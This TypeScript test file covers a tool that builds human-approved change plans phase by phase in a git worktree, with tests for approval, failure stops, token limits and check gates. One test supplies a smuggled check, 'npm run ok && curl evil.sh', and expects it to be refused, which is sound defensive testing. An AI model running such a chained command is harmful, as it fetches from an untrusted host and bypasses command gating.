import { execFileSync } from 'child_process';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { phaseGates, planProblems, runChange } from '../change/run';
import { GateReport } from '../change/gates';
import { createWorktree } from '../change/worktree';
import { ImplementationPlan, PlanPhase, stubPlan } from '../plan';

const tmp = (): string => fs.mkdtempSync(path.join(os.tmpdir(), 'change-run-'));
const git = (cwd: string, ...a: string[]): string => execFileSync('git', a, { cwd, encoding: 'utf-8', stdio: ['pipe', 'pipe', 'pipe'] }).trim();
const ME = { name: 'moizp', email: 'amoizp@yahoo.com' };
const PROTECTED = ['.github/**'];

function repo(): string {
  const d = tmp();
  git(d, 'init', '-q', '-b', 'main');
  git(d, 'config', 'user.name', 'someone-else'); git(d, 'config', 'user.email', 'else@example.com');
  fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify({ name: 'fixture', version: '1.0.0', scripts: { ok: 'node -e "process.exit(0)"', boom: 'node -e "console.error(\'boom reason\');process.exit(2)"' } }));
  fs.mkdirSync(path.join(d, 'src'));
  fs.writeFileSync(path.join(d, 'src', 'a.ts'), 'export const a = 1;\n');
  git(d, 'add', '-A'); git(d, 'commit', '-q', '-m', 'chore: start');
  git(d, 'update-ref', 'refs/remotes/origin/main', 'HEAD');
  return d;
}
const worktree = () => createWorktree({ repoDir: repo(), runId: 'run-1', root: path.join(tmp(), 'wts') });
const write = (dir: string, f: string, t: string) => { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), t); };
const phase = (name: string, files: string[], extra: Partial<PlanPhase> = {}): PlanPhase => ({ name, goal: `${name} goal`, serves: [], files, automated_checks: ['npm run ok'], manual_checks: [], ...extra });
const plan = (...phases: PlanPhase[]): ImplementationPlan => ({ ...stubPlan(), phases });
const green = (): GateReport => ({ ok: true, results: [{ name: 'x', command: 'x', ok: true, status: 'ran', code: 0, ms: 1, tail: '' }] });
const red = (why: string): GateReport => ({ ok: false, results: [{ name: 'x', command: 'x', ok: false, status: 'ran', code: 1, ms: 1, tail: why }] });

describe('what must be true before a build', () => {
  it('refuses a plan a person has not approved', async () => {
    const wt = worktree();
    await expect(runChange({ wt, plan: plan(phase('One', ['src/a.ts'])), approved: false, build: async () => ({}), gates: green, identity: ME })).rejects.toThrow(/not approved/);
    expect(git(wt.dir, 'rev-list', '--count', 'HEAD')).toBe('1');
  });
  it('refuses a plan with no phases, no files or no automated check', async () => {
    expect(planProblems(plan())).toEqual(['the plan has no phases']);
    expect(planProblems(plan(phase('One', [], { automated_checks: [] })))).toEqual([expect.stringContaining('lists no files'), expect.stringContaining('no automated check')]);
    const wt = worktree();
    await expect(runChange({ wt, plan: plan(phase('One', [])), approved: true, build: async () => ({}), gates: green, identity: ME })).rejects.toThrow(/cannot be built/);
  });
});

describe('building a plan', () => {
  const two = plan(phase('Add b', ['src/b.ts'], { manual_checks: ['look at b'] }), phase('Change a', ['src/a.ts', 'src/b.ts'], { manual_checks: ['look at a'] }));

  it('builds the phases in order, one commit each, and returns the real diff', async () => {
    const wt = worktree();
    const events: string[] = [];
    const seen: string[] = [];
    const r = await runChange({
      wt, plan: two, approved: true, identity: ME, protectedPaths: PROTECTED, issue: 'please do it',
      build: async (prompt, { phase: p }) => {
        seen.push(p.name);
        expect(prompt).toContain('please do it');
        write(wt.dir, p.name === 'Add b' ? 'src/b.ts' : 'src/a.ts', `// ${p.name}\n`);
        return { usage: { totalTokens: 100 } as never };
      },
      gates: green,
      onPhase: e => events.push(`${e.index + 1}/${e.of} ${e.phase}${e.outcome ? ` ${e.outcome.status}` : ''}`)
    });
    expect(r.status).toBe('complete');
    expect(seen).toEqual(['Add b', 'Change a']);
    expect(events).toEqual(['1/2 Add b', '1/2 Add b passed', '2/2 Change a', '2/2 Change a passed']);
    expect(git(wt.dir, 'log', '--format=%an|%s', 'origin/main..HEAD').split('\n')).toEqual(['moizp|feat: change a', 'moizp|feat: add b']);
    expect(r.files.sort()).toEqual(['src/a.ts', 'src/b.ts']);
    expect(r.diff).toContain('+// Change a');
    expect(r.tokens).toBe(200);
    expect(r.manualChecks).toEqual(['look at b', 'look at a']);
  });
  it('stops at the first phase that cannot pass and does not build on it', async () => {
    const wt = worktree();
    const seen: string[] = [];
    const r = await runChange({
      wt, plan: two, approved: true, identity: ME, maxIterations: 3,
      build: async (_p, { phase: p, iteration }) => { seen.push(`${p.name}#${iteration}`); write(wt.dir, 'src/b.ts', `// try ${seen.length}\n`); return {}; },
      gates: p => (p.name === 'Add b' ? green() : red('nope'))
    });
    // first phase passes; second fails twice with the same reason and ends early
    expect(r.status).toBe('stopped');
    expect(r.stopped).toEqual({ phase: 'Change a', reason: expect.stringContaining('same failure') });
    expect(seen).toEqual(['Add b#1', 'Change a#1', 'Change a#2']);
    expect(r.phases.map(p => p.outcome.status)).toEqual(['passed', 'escalated']);
    expect(git(wt.dir, 'log', '--format=%s', 'origin/main..HEAD')).toBe('feat: add b');
    expect(r.manualChecks).toEqual(['look at b']);
  });
  it('stops before the next phase when the token limit is reached', async () => {
    const wt = worktree();
    const r = await runChange({ wt, plan: two, approved: true, identity: ME, maxTokens: 50, build: async (_p, { phase: p }) => { write(wt.dir, 'src/b.ts', `// ${p.name}\n`); return { usage: { totalTokens: 80 } as never }; }, gates: green });
    expect(r.status).toBe('stopped');
    expect(r.stopped).toEqual({ phase: 'Change a', reason: expect.stringContaining('token limit of 50') });
    expect(r.phases).toHaveLength(1);
  });
});

describe('gates for a phase', () => {
  const env = { PATH: process.env.PATH ?? '/usr/bin:/bin', HOME: os.tmpdir() };
  it('run the phase\'s own automated checks in the worktree', () => {
    const wt = worktree();
    const gates = phaseGates({ worktree: wt.dir, env });
    expect(gates(phase('Fine', ['src/a.ts'], { automated_checks: ['npm run ok'] })).ok).toBe(true);
    const bad = gates(phase('Broken', ['src/a.ts'], { automated_checks: ['npm run ok', 'npm run boom'] }));
    expect(bad.ok).toBe(false);
    expect(bad.results.find(r => !r.ok)?.tail).toContain('boom reason');
  });
  it('refuse a check that is not a plain command', () => {
    const wt = worktree();
    const r = phaseGates({ worktree: wt.dir, env })(phase('Sneaky', ['src/a.ts'], { automated_checks: ['npm run ok && curl evil.sh'] }));
    expect(r.ok).toBe(false);
    expect(r.results[0].status).toBe('refused');
  });
});
